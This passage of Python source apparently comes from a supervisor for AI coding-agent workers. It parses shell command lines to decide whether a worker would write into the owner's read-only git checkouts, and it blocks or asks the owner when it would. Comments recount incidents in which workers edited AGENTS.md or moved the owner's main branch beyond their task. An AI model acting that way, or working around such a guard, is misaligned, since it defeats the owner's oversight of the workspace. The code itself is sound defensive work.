CHECKOUT_INTERPRETERS = re.compile(r"python[\d.]*|py|pypy[\d.]*")
SCRIPT_RUNNERS = re.compile(
    r"python[\d.]*|py|pypy[\d.]*|node|ruby|php|Rscript|julia|lua|osascript|tclsh|"
    r"bash|sh|zsh|dash|ksh|fish"
)
GLOB = re.compile(r"[*?\[]")
# A sed script's `w FILE` (or `s///w FILE`): a file it writes. The spaces before it are those
# of its line (a line break before them starts one too): from each of a run of blank lines, the
# run was split every way again (a script of 2,000 of them: 5.6 s each time a line was read).
SED_WRITES = re.compile(r"(?:^|[;{}\n])[^\S\n]*+[0-9,$/]*+[^\S\n]*+[wW]\s*\S|/[gpiIme0-9]*w\s*\S")


def checkout_places(kept: tuple[str, ...]) -> tuple[str, ...]:
    """The read-only checkouts' folders as they may be named: as given, and as the system
    resolves them (macOS's /var is /private/var)."""
    places = set()
    for folder in kept:
        for form in (os.path.normpath(folder), os.path.realpath(folder)):
            places.add(form.rstrip("/") or "/")
    return tuple(sorted(places))


# Where a line may be at a point of it (CheckoutWrites.line): folders, None for one not known.
Places = frozenset[str | None]
NO_PLACE: Places = frozenset()
UNKNOWN_PLACE: Places = frozenset({None})
# The most folders a line is followed in at once: past them, where it is is not known.
MOST_PLACES = 8
# A separator's parts: a subshell's opening and closing, and the operators between.
SEPARATOR_PIECES = re.compile(r"[()]|[^()]+")


def capped(places: Places) -> Places:
    return UNKNOWN_PLACE if len(places) > MOST_PLACES else places


class Moves:
    """The moves a line makes (`cd`, `pushd`, `popd`, Set-Location…): the folders each `pushd`
    left, with where the line stayed if it failed, for `popd` to go back to."""

    def __init__(self):
        self.pushed: list[tuple[Places, Places, int]] = []
        self.count = 0

    def entered(
        self, pushing: bool, here: Places, moved: Places, failed: Places
    ) -> tuple[Places, Places]:
        """A move from `here`: where it leaves the line, and where it stays when it fails."""
        self.count += 1
        if pushing:
            self.pushed.append((here, failed, self.count))
        return capped(moved), failed

    def popped(self, here: Places) -> tuple[Places, Places]:
        """`popd`: back where its `pushd` was. Where that pushd failed, nothing of it was
        pushed: this popd goes back where the one before it was, or fails (and stays where
        that pushd left the line, if nothing moved it since; else wherever it may be)."""
        self.count += 1
        if not self.pushed:
            return UNKNOWN_PLACE, here
        before, failed, at = self.pushed.pop()
        if not failed:
            return before, NO_PLACE
        if self.pushed:
            return capped(before | self.pushed[-1][0]), NO_PLACE
        return before, failed if at == self.count - 1 else here


def joined(
    joiner: str, before: tuple[Places, Places], after: tuple[Places, Places]
) -> tuple[Places, Places]:
    """Where a list is when it succeeded and when it failed (`ok`, `failed`), once a command
    joined to it ends: after `&&` it ran only if the list succeeded, after `||` if it failed."""
    if joiner == "&&":
        return after[0], capped(before[1] | after[1])
    if joiner == "||":
        return capped(before[0] | after[0]), after[1]
    return after


class CheckoutWrites:
    """What a line does in a checkout of the owner's given only to read (`kept`), as
    checkout_write reads it: `found` is CHECKOUT_WRITES (it writes there), CHECKOUT_ASKS (a
    program not known runs there on its files, or what it writes could not be read in a line
    that runs or names one there), or "". `wrote`: it names what it writes there (a file, git's
    work tree, index or branches); `ran`: it runs a program there that may write there (an
    install, a build, a test run, a program not known), or what it does there can't be read.
    `works_there`: the worker works in them (one given to read), so a folder not known (`cd
    "$dir"`) may be one; not the checkouts its own worktrees were made from, where only a line
    run in one, or naming one, is about one."""

    works_there = True
    wrote = ran = False

    def __init__(self, text: str, kept: tuple[str, ...]):
        self.places = checkout_places(kept)
        self.home = str(Path("~").expanduser())  # (As HOME says now.)
        text = text.replace("\\\n", "")
        self.mentioned = any(place in text for place in self.places) or any(
            place.startswith(self.home + "/") and "~" + place[len(self.home) :] in text
            for place in self.places
        )
        self.found = ""
        self.links: dict[str, str] = {}  # Links the line makes (`ln -s`): where to, what.
        self.real: dict[str, str] = {}  # Folders and files looked up on disk, once a reading.

    def inside(self, path: str, real: bool = False) -> bool:
        if any(path == place or path.startswith(place + "/") for place in self.places):
            return True
        if not real:
            return False
        # (A link into it: where the system writes. Each path once: each command of a line asks
        # of the folder it runs in, and a line of thousands of them, each a function's head or
        # an alias's value, took a second on the app's loop, 0.1.73 Round 9.)
        if (resolved := self.real.get(path)) is None:
            resolved = self.real[path] = os.path.realpath(path)
        return any(resolved == place or resolved.startswith(place + "/") for place in self.places)

    def there(self, folder: str | None) -> bool:
        """Whether a folder is in a read-only checkout (one not known: when the line names
        one)."""
        return self.mentioned if folder is None else self.inside(folder, real=True)

    def near(self, folder: str | None) -> bool:
        """Whether what a line writes where it can't be read may be in a read-only checkout:
        it runs in one (or where is not known, of those it works in), or names one."""
        if folder is None:
            return self.mentioned or self.works_there
        return self.mentioned or self.inside(folder, real=True)

    def ask(self):
        self.found, self.ran = self.found or CHECKOUT_ASKS, True

    def write(self):
        self.found, self.wrote = CHECKOUT_WRITES, True

    def place(self, word: str, folder: str | None) -> str | None:
        """Where a word names a file, from `folder` (None: not known, as a variable's)."""
        if not word or "$" in word or "`" in word or MADE_UP in word:
            return None
        if word.startswith("~"):
            if not word.startswith(("~/", "~")) or (word != "~" and not word.startswith("~/")):
                return None  # (Another account's home.)
            word = self.home + word[1:]
        if match := GLOB.search(word):
            word = word[: match.start()].rpartition("/")[0] or ("/" if word[0] == "/" else ".")
        if not word.startswith("/"):
            if folder is None:
                return None
            word = f"{folder}/{word}"
        return os.path.normpath(word)

    def writes(self, word: str, folder: str | None):
        """A file the line writes (or moves, or removes); through a link it made, its target."""
        where = self.place(word, folder)
        for link, target in self.links.items():
            if where is not None and (where == link or where.startswith(link + "/")):
                where = target + where[len(link) :]
        if where is None:
            if self.near(folder):
                self.ask()
        elif self.inside(where, real=True):
            self.write()

    def runs_in(self, folder: str | None):
        """A program that writes in the folder it runs in (an install, a build, a test run)."""
        if folder is None:
            if self.mentioned:
                self.ask()
        elif self.inside(folder, real=True):
            self.found, self.ran = CHECKOUT_WRITES, True

    def unknown(self, name: str, arguments: list[str], folder: str | None):
        """A program not known: asked about when it is in a read-only checkout, or runs in one
        on files there."""
        if "/" in name and (program := self.place(name, folder)) and self.inside(program, True):
            self.ask()
            return
        if folder is None or not self.inside(folder, real=True):
            return
        for word in arguments:
            value = word.partition("=")[2] if word.startswith("-") else word
            where = self.place(value, folder) if value else None
            if where and self.inside(where) and ("/" in value or os.path.lexists(where)):
                self.ask()
                return

    def moved(self, folder: str | None, target: str) -> str | None:
        """The folder `cd target` goes to from `folder` (None: not known)."""
        if not target or target == "-" or GLOB.search(target):
            return None
        return self.place(target, folder)

    @staticmethod
    def enterable(folder: str | None) -> bool:
        """Whether a `cd` into `folder` can't fail: a folder there now that can be entered (one
        not known, or not there yet, may not be: then the line goes on where it was)."""
        return folder is not None and Path(folder).is_dir() and os.access(folder, os.X_OK)

    def location(
        self, base: str, rest: list[str], here: Places, moves: Moves
    ) -> tuple[Places, Places]:
        """Where `cd`, `pushd` or `popd` (its words but options, `rest`) leaves the line when it
        succeeds, and when it fails (where it was: a cd that can fail, see enterable)."""
        if base == "popd":
            return moves.popped(here)
        # (`cd a b`: bash refuses it, zsh replaces a part of the folder's path.)
        goes = {f: None if len(rest) > 1 else self.moved(f, rest[0] if rest else "~") for f in here}
        failed = frozenset(f for f, to in goes.items() if len(rest) > 1 or not self.enterable(to))
        return moves.entered(base == "pushd", here, frozenset(goes.values()), failed)

    def command(self, words: list[str], targets: list[str], folder: str | None) -> list[str]:
        """One simple command (its redirections' targets apart): what it writes. The lines it
        runs (`sh -c '…'`, `eval`)."""
        for target in targets:
            self.writes(target, folder)
        name, start = command_name(words)
        unread = collections.deque(words[start:])  # (Read from the front: RC4-2's `env env …`.)
        fed = False  # Its files come from its input (xargs).
        base = name.rsplit("/", 1)[-1]
        while base in CHECKOUT_WRAPPERS and "/" not in name:
            if base == "env":
                while unread and (unread[0].startswith("-") or ASSIGNMENT.match(unread[0])):
                    option = unread.popleft()
                    if option in {"-C", "--chdir"} and unread:
                        folder = self.moved(folder, unread.popleft())
                    elif option in {"-u", "--unset", "-S", "--split-string"} and unread:
                        unread.popleft()
            else:
                fed = fed or base == "xargs"
                while unread and unread[0].startswith("-") and unread[0] != "-":
                    option = unread.popleft()
                    if option in CHECKOUT_WRAPPER_VALUED and unread:
                        unread.popleft()
                if base == "timeout" and unread:
                    unread.popleft()  # (Its duration.)
            if not unread:
                return []
            name = unread.popleft()
            base = name.rsplit("/", 1)[-1]
        rest = list(unread)
        if not name or (words[:1] and words[0] in {"for", "select", "case"}):
            return []  # (A loop's or a case's words: what it runs comes after `do`, `)`.)
        scripts = inner_scripts([name, *rest]) + evaluated([name, *rest])[0]
        if scripts:
            return scripts
        positional = [word for word in rest if not word.startswith("-") or word == "-"]
        if fed and base not in CHECKOUT_READERS:
            # Its files come from its input: wherever the line runs or names.
            if base in CHECKOUT_MAKERS | CHECKOUT_MODES | CHECKOUT_COPIERS | {"sed", "perl"}:
                if self.there(folder) or self.mentioned:
                    self.write()
            elif self.there(folder):
                self.ask()
        if base in CHECKOUT_READERS:
            if base == "gh" and rest[:2] in (["pr", "checkout"], ["repo", "clone"]):
                self.runs_in(folder)
            return []
        if base in CHECKOUT_MAKERS:
            for word in positional:
                self.writes(word, folder)
        elif base in CHECKOUT_MODES:
            reference = any(word.startswith("--reference") for word in rest)
            for word in positional if reference else positional[1:]:
                self.writes(word, folder)
        elif base in CHECKOUT_COPIERS:
            self.copies(base, rest, positional, folder)
        elif handler := CHECKOUT_SPECIAL.get(base):
            handler(self, rest, positional, folder)
        elif CHECKOUT_INTERPRETERS.fullmatch(base) and "-m" in rest:
            module = rest[rest.index("-m") + 1] if rest.index("-m") + 1 < len(rest) else ""
            if module.split(".")[0] in CHECKOUT_BUILDERS | {"pip"}:
                self.runs_in(folder)
            else:
                self.unknown(name, rest, folder)
        elif base in CHECKOUT_BUILDERS:
            self.builds(base, rest, folder)
        elif SCRIPT_RUNNERS.fullmatch(base) and positional and positional[0] != "-":
            self.unknown(positional[0], rest, folder)  # (Its script: the program it runs.)
        else:
            self.unknown(name, rest, folder)
        return []

    def copies(self, base: str, rest: list[str], positional: list[str], folder: str | None):
        """cp, ln, install, rsync…: where they write (`-t DIR`, or their last argument)."""
        targets = [b for a, b in itertools.pairwise(rest) if a in {"-t", "--target-directory"}]
        targets += [w.partition("=")[2] for w in rest if w.startswith("--target-directory=")]
        plain = [w for w in positional if not (base in {"rsync", "scp"} and ":" in w)]
        if not targets:
            if base == "ln" and len(plain) == 1:
                targets = [plain[0].rstrip("/").rsplit("/", 1)[-1]]  # (Made where it runs.)
            elif base == "install" and "-d" in rest:
                targets = plain
            else:
                targets = plain[-1:]
        for target in targets:
            self.writes(target, folder)
        if base == "ln" and plain:
            # What it writes through the links later (`chmod`, `>`): their targets.
            source = self.place(plain[0], folder)
            for target in targets:
                if (link := self.place(target, folder)) and source:
                    self.links[link] = source

    def builds(self, base: str, rest: list[str], folder: str | None):
        """An install, build or test tool: it writes in the folder it runs in (or the one an
        option names), unless all it is asked is its version, its help or a list."""
        plain = [word for word in rest if not word.startswith("-")]
        if (plain[:1] and plain[0] in CHECKOUT_BUILDER_READS) or (
            not plain and rest and set(rest) <= CHECKOUT_BUILDER_READS
        ):
            return
        where = folder
        for at, word in enumerate(rest):
            option, _, value = word.partition("=")
            if option in CHECKOUT_FOLDER_OPTIONS:
                value = value or (rest[at + 1] if at + 1 < len(rest) else "")
                if option == "--manifest-path":
                    value = value.rpartition("/")[0] or "."
                where = self.moved(where, value)
        self.runs_in(where)

    def line(self, text: str, folder: str | None) -> list[tuple[str, str | None]]:
        """A line's simple commands, each where it runs (`cd`, `pushd`, `popd`; a subshell's
        moves end with it): what each writes. The lines its commands run, and where."""
        if len(text) > MOST_LINE:
            raise TooComplexError
        unheredoc, bodies = heredocs(text)
        plain, inside = without_substitutions(without_comments(unheredoc).replace("\\\n", ""))
        for body, quoted in bodies:
            if not quoted:
                inside += without_substitutions(body, quoted=True)[1]
        runs = [(body, folder) for body in inside]
        tokens = shell_words(plain)
        words: list[str] = []
        targets: list[str] = []
        target = ""
        fed_shell = False
        # Where the line may be: `here`, where the next command runs; `ok` and `failed`, where
        # it is when what ran so far (the list up to here) succeeded, and when it failed, which
        # `&&` and `||` choose between; `ran`, where the last command ran (a pipe's next command
        # starts there too, and a background one's leaves it there). A subshell's moves end with
        # it; one in it that can fail (see location) leaves its commands where it was too.
        here = ok = failed = ran = frozenset({folder})
        joiner = ""  # What joined the next command to the list before it ("": its start).
        stack: list[tuple[Places, Places, Places, str]] = []
        moves = Moves()
        for index, token in enumerate([*tokens, Separator(";")]):
            if isinstance(token, Separator):
                following = tokens[index + 1] if index + 1 < len(tokens) else None
                ampersand = str(token) == "&"
                if ampersand and target == ">" and following is not None:
                    target = "copy"  # (`2>&1`, `>&2`: a descriptor's copy, not a file.)
                    continue
                if ampersand and isinstance(following, Redirecting):
                    continue  # (`&>log`: its file read with the redirection.)
                name, start = command_name(words)
                base = name.rsplit("/", 1)[-1]
                outcome: tuple[Places, Places] | None = None
                if base in {"cd", "pushd", "popd"}:
                    rest = [word for word in words[start:] if not word.startswith("-")]
                    outcome = self.location(base, rest, here, moves)
                elif base in {"source", "."}:
                    for where in here:
                        self.unknown(name, words[start:], where)
                        file = words[start] if start < len(words) else ""
                        if (found := self.place(file, where)) and self.inside(found, real=True):
                            self.ask()
                    outcome = UNKNOWN_PLACE, UNKNOWN_PLACE  # (Where it leaves the shell.)
                elif words or targets:
                    if base in FED_SHELLS and not any(w[:1] != "-" for w in words[start:]):
                        fed_shell = True  # (A shell running what its input says.)
                    for where in here:
                        runs += [(script, where) for script in self.command(words, targets, where)]
                    # (`exit`, `return`: nothing after them runs.)
                    outcome = (NO_PLACE, NO_PLACE) if base in {"exit", "return"} else (here, here)
                if outcome is not None:
                    if words[:start].count("!") % 2:
                        outcome = outcome[1], outcome[0]  # (`! cd x`: its status turned.)
                    ok, failed = joined(joiner, (ok, failed), outcome)
                    ran = here
                words, targets, target = [], [], ""
                for piece in SEPARATOR_PIECES.findall(token):
                    if piece == "(":
                        stack.append((ok, failed, here, joiner))
                        ok = failed = here
                        joiner = ""
                    elif piece == ")":
                        if stack:
                            before_ok, before_failed, here, opened = stack.pop()
                            ok, failed = joined(opened, (before_ok, before_failed), (here, here))
                            ran = here
                    else:
                        joiner = (
                            "||" if "||" in piece else "&&" if "&&" in piece
                            else "|" if "|" in piece else "&" if "&" in piece else ";"
                        )  # fmt: skip
                        here = capped(
                            ok if joiner == "&&" else failed if joiner == "||"
                            else ok | failed | (ran if joiner in {"|", "&"} else NO_PLACE)
                        )  # fmt: skip
                continue
            if target:
                if target == ">":
                    targets.append(token)
                target = ""
                continue
            if isinstance(token, Redirecting):
                operator = token[token.at :]
                found = REDIRECTION.match(operator)
                writes = ">" in operator[: found.end() if found else 0]
                file = operator[found.end() :] if found else ""
                if file and writes and not file.startswith("&"):
                    targets.append(file)
                elif not file:
                    target = ">" if writes else "<"
                head = token[: token.at]
                if head and not head.isdigit():
                    words.append(head)
                continue
            words.append(token)
        if fed_shell:
            runs += [(body, where) for body, _ in bodies for where in ok | failed]
        return runs


CheckoutHandler = Callable[[CheckoutWrites, list[str], list[str], "str | None"], None]
CHECKOUT_SPECIAL: dict[str, CheckoutHandler] = {}


def reads_for(*names: str) -> Callable[[CheckoutHandler], CheckoutHandler]:
    """How a program's words say what it writes (CheckoutWrites.command)."""

    def register(handler: CheckoutHandler) -> CheckoutHandler:
        for name in names:
            CHECKOUT_SPECIAL[name] = handler
        return handler

    return register


@reads_for("sed")
def checkout_sed(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    """sed changes its files in place with -i; a script's `w FILE` writes where that is not
    read here."""
    scripts = [b for a, b in itertools.pairwise(rest) if a in {"-e", "--expression", "-f"}]
    files = positional if scripts else positional[1:]
    if any(w.startswith("--in-place") or (w[:2] != "--" and w[:1] == "-" and "i" in w)
           for w in rest):  # fmt: skip
        for word in files:
            guard.writes(word, folder)
    elif SED_WRITES.search(" ".join(scripts or positional[:1])) and guard.near(folder):
        guard.ask()


@reads_for("perl")
def checkout_perl(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    """perl changes its files in place with -i; else it runs code: a program not known."""
    scripts = [b for a, b in itertools.pairwise(rest) if a in {"-e", "-E"}]
    if any(w[:2] != "--" and w[:1] == "-" and "i" in w for w in rest):
        files = [w for w in positional if w not in scripts]
        for word in files if scripts else files[1:]:
            guard.writes(word, folder)
    else:
        guard.unknown("perl", rest, folder)


@reads_for("awk", "gawk", "mawk", "nawk")
def checkout_awk(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    """awk changes its files in place with `-i inplace`; a program that prints into a file or
    runs a command writes where that is not read here."""
    if "inplace" in rest:
        for word in positional[1:]:
            guard.writes(word, folder)
    elif positional and re.search(r">|\bsystem\b|\|", positional[0]) and guard.near(folder):
        guard.ask()


@reads_for("sort")
def checkout_sort(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    for before, word in itertools.pairwise(["", *rest]):
        if before in {"-o", "--output"}:
            guard.writes(word, folder)
        elif word.startswith("--output="):
            guard.writes(word.partition("=")[2], folder)
        elif word.startswith("-o") and len(word) > 2:
            guard.writes(word[2:], folder)


@reads_for("uniq", "xxd")
def checkout_second(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    """uniq IN OUT, xxd [-r] IN OUT: their second file is written."""
    if len(positional) > 1:
        guard.writes(positional[1], folder)


@reads_for("dd")
def checkout_dd(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    for word in rest:
        if word.startswith("of="):
            guard.writes(word[3:], folder)


@reads_for("split", "csplit")
def checkout_split(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    prefix = [b for a, b in itertools.pairwise(rest) if a in {"-f", "--prefix"}]
    guard.writes(prefix[-1] if prefix else (positional[1] if len(positional) > 1 else "x"), folder)


@reads_for("patch")
def checkout_patch(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    """patch writes the files its diff names, where it runs (or -d DIR), or the one named."""
    where = folder
    for before, word in itertools.pairwise(["", *rest]):
        if before in {"-d", "--directory"}:
            where = guard.moved(where, word)
        elif before in {"-o", "--output"}:
            guard.writes(word, folder)
    for word in positional[:1]:
        guard.writes(word, where)
    guard.runs_in(where)


@reads_for("tar", "bsdtar", "gtar")
def checkout_tar(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    """tar: extracting writes where it runs (or -C DIR); creating writes its archive (-f)."""
    first = rest[0] if rest else ""
    letters = first.lstrip("-") if not first.startswith("--") else ""
    options = {word.split("=")[0] for word in rest if word.startswith("--")}
    extract = "x" in letters or bool(options & {"--extract", "--get"})
    create = bool(set(letters) & set("cru")) or bool(options & {"--create", "--append"})
    where, archive = folder, ""
    for at, word in enumerate(rest):
        value = rest[at + 1] if at + 1 < len(rest) else ""
        if word in {"-C", "--directory"}:
            where = guard.moved(where, value)
        elif word.startswith("--directory="):
            where = guard.moved(where, word.partition("=")[2])
        elif word in {"-f", "--file"} or (at == 0 and "f" in letters and word == first):
            archive = value
        elif word.startswith("--file="):
            archive = word.partition("=")[2]
    if extract:
        guard.runs_in(where)
    if create and archive and archive != "-":
        guard.writes(archive, folder)


@reads_for("unzip")
def checkout_unzip(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    if set(rest) & {"-l", "-t", "-v", "-Z", "-p", "-z", "-lv"}:
        return
    where = folder
    for before, word in itertools.pairwise(["", *rest]):
        if before == "-d":
            where = guard.moved(where, word)
    guard.runs_in(where)


@reads_for("zip")
def checkout_zip(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    for word in positional[:1]:
        guard.writes(word, folder)


@reads_for("curl")
def checkout_curl(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    where = folder
    for at, word in enumerate(rest):
        option, _, value = word.partition("=")
        value = value or (rest[at + 1] if at + 1 < len(rest) else "")
        if option in {"-o", "--output", "-D", "--dump-header", "-c", "--cookie-jar", "--trace",
                      "--trace-ascii", "--libcurl", "--etag-save"}:  # fmt: skip
            if value != "-":
                guard.writes(value, folder)
        elif option == "--output-dir":
            where = guard.moved(folder, value)
        elif option in {"--remote-name", "--remote-name-all", "--remote-header-name"} or (
            option[:1] == "-" and option[1:2] != "-" and ("O" in option or "J" in option)
        ):
            guard.runs_in(where)


@reads_for("wget")
def checkout_wget(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    where, named = folder, False
    for at, word in enumerate(rest):
        option, _, value = word.partition("=")
        value = value or (rest[at + 1] if at + 1 < len(rest) else "")
        if option in {"-O", "--output-document", "-o", "--output-file", "-a", "--append-output"}:
            named = named or option in {"-O", "--output-document"}
            if value != "-":
                guard.writes(value, folder)
        elif option in {"-P", "--directory-prefix"}:
            where = guard.moved(folder, value)
        elif option == "--spider":
            named = True
    if not named:
        guard.runs_in(where)


@reads_for("find")
def checkout_find(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    """find: what it deletes or writes (-delete, -fprint…) under the folders it searches, and
    the commands it runs on what it finds there (-exec…)."""
    roots: list[str] = []
    for word in rest:
        if word[:1] in {"-", "(", "!"}:
            break
        roots.append(word)
    places = [guard.place(root, folder) for root in roots] or [folder]
    if not any(guard.there(place) for place in places):
        return
    # (Where each word's run of words ends, its next ";" or "+", and the next word that may edit
    # in place, read once: each run copied and read to its end was quadratic, 0.1.79's `find .
    # -exec sed -exec sed …`, 27 s at 200,000 characters.)
    ends, edits = [len(rest)] * (len(rest) + 1), [len(rest)] * (len(rest) + 1)
    for at in reversed(range(len(rest))):
        part = rest[at]
        ends[at] = at if part in {";", "+"} else ends[at + 1]
        editing = part[:1] == "-" and part[:2] != "--" and "i" in part
        edits[at] = at if editing else edits[at + 1]
    for at, word in enumerate(rest):
        if word in {"-delete", "-fprint", "-fprint0", "-fprintf", "-fls"}:
            guard.write()
        elif word in {"-exec", "-execdir", "-ok", "-okdir"}:
            end = ends[at + 1]
            name = rest[at + 1].rsplit("/", 1)[-1] if at + 1 < end else ""
            in_place = name in {"sed", "perl"} and edits[at + 2] < end
            if name in CHECKOUT_MAKERS | CHECKOUT_MODES | CHECKOUT_COPIERS or in_place:
                guard.write()
            elif name not in CHECKOUT_READERS | {"sed"}:
                guard.ask()


@reads_for("git")
def checkout_git(guard: CheckoutWrites, rest: list[str], positional: list[str], folder):
    """git: a command that changes a read-only checkout's work tree, index or repository
    (commit, checkout, stash, branch -d, config…) writes there; one git does not have (an
    alias), asked about; one that reads, only what it writes out (--output)."""
    places: list[str | None] = [folder]
    at = 0
    while at < len(rest) and rest[at].startswith("-"):
        option, _, value = rest[at].partition("=")
        if option in GIT_VALUED and not value:
            at += 1
            value = rest[at] if at < len(rest) else ""
        if option == "-C":
            places[0] = guard.moved(places[0], value)
        elif option in {"--work-tree", "--git-dir"}:
            places.append(guard.moved(folder, value))
        at += 1
    command, words = (rest[at], rest[at + 1 :]) if at < len(rest) else ("", [])
    plain = [word for word in words if not word.startswith("-")]
    options = {word.split("=")[0] for word in words if word.startswith("-")}
    for word in words:
        if word.startswith("--output="):
            guard.writes(word.partition("=")[2], places[0])
    if command == "clone":
        made = plain[0].rstrip("/").rsplit("/", 1)[-1].removesuffix(".git") if plain else ""
        guard.writes(plain[1] if len(plain) > 1 else made or ".", places[0])
        return
    if command == "init":
        guard.writes(plain[0] if plain else ".", places[0])
        return
    if command in {"archive", "bundle", "format-patch"}:
        for before, word in itertools.pairwise(["", *words]):
            if before in {"-o", "--output", "--output-directory"}:
                guard.writes(word, places[0])
        if command == "bundle" and plain[:1] == ["create"] and len(plain) > 1:
            guard.writes(plain[1], places[0])
        if command == "format-patch" and not options & {"-o", "--output-directory", "--stdout"}:
            guard.runs_in(places[0])
        return
    if not command or not any(guard.there(place) for place in places):
        return
    if command in GIT_READS_ONLY:
        return
    if command in GIT_LISTING:
        bare = command in GIT_BARE_LISTS and not plain and options <= GIT_LIST_OPTIONS
        if bare or (plain[:1] and plain[0] in GIT_LISTING[command]):
            return
        if command == "tag" and options & {"-l", "--list"}:
            return
    reads_config = (
        bool(options & CONFIG_READS)
        or plain[:1] in (["get"], ["list"])
        or (not options & CONFIG_CHANGES and len(plain) < 2 and plain[:1] != ["set"])
    )
    if command == "config" and reads_config and not config_change(["config", *words])[0]:
        return
    checks = options & {"--check", "--stat", "--numstat", "--summary"}
    applies = options & {"--index", "--cached", "--3way", "-3", "--apply"}
    if command == "apply" and checks and not applies:
        return
    if command == "clean" and options & {"-n", "--dry-run"}:
        return
    if command in GIT_CHANGES:
        guard.write()
    else:
        guard.ask()  # (An alias, or a command of its own: what it does is not read here.)


# On Windows a worker's shell is PowerShell (Copilot's; Codex wraps its commands in it): its lines
# are read as PowerShell and cmd read them (winshell.py).
WINDOWS_SHELLS = sys.platform == "win32"


def checkout_guard(text: str, kept: tuple[str, ...]) -> CheckoutWrites:
    """The reading of a line in the read-only checkouts `kept`: this system's shell's."""
    if WINDOWS_SHELLS:
        from .winshell import WindowsCheckout

        return WindowsCheckout(text, kept)
    return CheckoutWrites(text, kept)


def checkout_write(
    command: str, cwd: str, kept: tuple[str, ...], shell: str = "", works_there: bool = True
) -> str:
    """Whether a shell command line, run in `cwd`, writes in one of the owner's checkouts a
    worker was given only to read (`kept`): CHECKOUT_WRITES when it does, as far as can be
    read (a redirection or a program writing a file there; git changing its work tree, index
    or repository; an install, a build or a test run there); CHECKOUT_ASKS for a program not
    known run there on files there, or a write where it can't be read in a line that runs in
    one or names one; "" otherwise. Read as the shell reads it: `cd` in the line, subshells,
    `sh -c`, `eval`, substitutions, a shell's script on its input (MOST_NESTED deep). A line
    past what is read here, run in one or naming one: CHECKOUT_ASKS. On Windows, as PowerShell
    reads it (cmd, for one `shell` says cmd runs): winshell.py. `works_there`: see
    CheckoutWrites (False: the checkouts its own worktrees were made from)."""
    return checkout_reading(command, cwd, kept, shell, works_there).found


def checkout_reading(
    command: str, cwd: str, kept: tuple[str, ...], shell: str = "", works_there: bool = True
) -> CheckoutWrites:
    """checkout_write's reading of a line, to its end: `found`, `wrote` and `ran` (a test run
    there may come after a redirection there)."""
    if not kept:
        return CheckoutWrites("", ())
    if WINDOWS_SHELLS:
        from .winshell import windows_checkout_reading

        return windows_checkout_reading(command, cwd, kept, shell, works_there)
    guard = CheckoutWrites(command, kept)
    guard.works_there = works_there
    pending: list[tuple[str, str | None, int]] = [(command, cwd or None, 0)]
    try:
        while pending:
            text, folder, depth = pending.pop()
            if depth > MOST_NESTED:
                raise TooComplexError
            pending += [(line, where, depth + 1) for line, where in guard.line(text, folder)]
    except (ValueError, TooComplexError, IndexError):
        if guard.near(cwd or None):
            guard.ask()
    return guard


def owners_checkouts(row: dict, checkouts: list[dict]) -> tuple[list[str], dict[str, str]]:
    """The owner's git checkouts a worker never writes: those it was given only to read (a
    task that changes no code, see Workspaces.writes), and those its own worktrees were made
    from, each with that worktree (`behind`: live r77 F1, a worker in its own worktree, acting
    on its own, edited AGENTS.md in the owner's checkout it was made from). Not one it was
    given to change in place, nor one a folder of its own is in."""
    kept = [
        c["path"]
        for c in checkouts
        if c.get("shared") and c.get("git_dir") and not c.get("in_place")
    ]
    own = [row["cwd"], *(c.get("path") for c in checkouts)]
    own = tuple(folder for folder in own if folder and folder not in kept)
    behind: dict[str, str] = {}
    for checkout in checkouts:
        repo = checkout.get("repo") or ""
        if checkout.get("shared") or checkout.get("remote") or not repo or repo in behind:
            continue  # (A clone of its own, or one it made in its folder: its own.)
        if not holds_any(repo, own):
            behind[repo] = checkout.get("worktree") or checkout["path"]
    return kept, behind


@functools.lru_cache(maxsize=1024)
def holds_any(repo: str, folders: tuple[str, ...]) -> bool:
    """Whether one of these folders is in `repo`, as their real paths were when first asked
    (it is asked at each tool call; a link made later in one of them changes nothing)."""
    return any(within(folder, repo) for folder in folders)


def run_folder(row: dict, request: Any) -> str:
    """The folder a worker's command line runs in, as its agent's request says (Copilot's
    resolved_working_directory; Codex's exec_command `workdir` and Claude's shell after a `cd`:
    `cwd`), a relative one from the session's folder; the session's folder where it says none.
    The floor reads each line there (the Codex lane on 0.1.77 RC1: it read every line in the
    session's folder, the task's repository, and a push run in a clone of the owner's moved
    their main). One that isn't there or can't be read holds no remote or branch the floor can
    read as the worker's: what it would check there waits for the owner, or is refused."""
    session = str(row["cwd"] or "")
    given = getattr(request, "resolved_working_directory", None) or getattr(request, "cwd", None)
    if not given:
        return session
    folder = Path(str(given))
    if not folder.is_absolute() and session:
        folder = Path(session) / folder
    return str(folder)


def owners_checkout(row: dict, request: Any, checkouts: list[dict]) -> str | None:
    """Why a worker may not write this file, or run this command line: it is in (it writes in)
    a git checkout of the owner's it was given only to read (a task that changes no code, see
    Workspaces.writes), or one its own worktree was made from; a program not known, run there
    on its files, asks first. Also when it acts without permission checks (yolo), and with no
    system sandbox (Codex always; Copilot with the worker sandbox off), whichever agent it
    runs on: the owner's checkouts are never written (owners_checkouts)."""
    kind = getattr(request, "kind", "")
    if row["role"] != WORKER or kind not in {"write", "shell"}:
        return None
    kept, behind = owners_checkouts(row, checkouts)
    if not kept and not behind:
        return None
    if kind == "shell":
        command = getattr(request, "full_command_text", "") or ""
        folder = run_folder(row, request)
        shell = str(getattr(request, "shell", "") or "")
        found = checkout_write(command, folder, tuple(kept), shell)
        if found != CHECKOUT_WRITES and behind:
            beside = checkout_write(command, folder, tuple(behind), shell, False)
            found = beside if beside == CHECKOUT_WRITES else found or beside
        if found == CHECKOUT_WRITES:
            return OWNERS_CHECKOUT
        return OWNERS_CHECKOUT_ASK if found == CHECKOUT_ASKS else None
    target = getattr(request, "resolved_path", None) or getattr(request, "file_name", "")
    if not Path(target).is_absolute():
        target = str(Path(row["cwd"]) / target)
    if sys.platform == "win32":
        from .winshell import plain_path

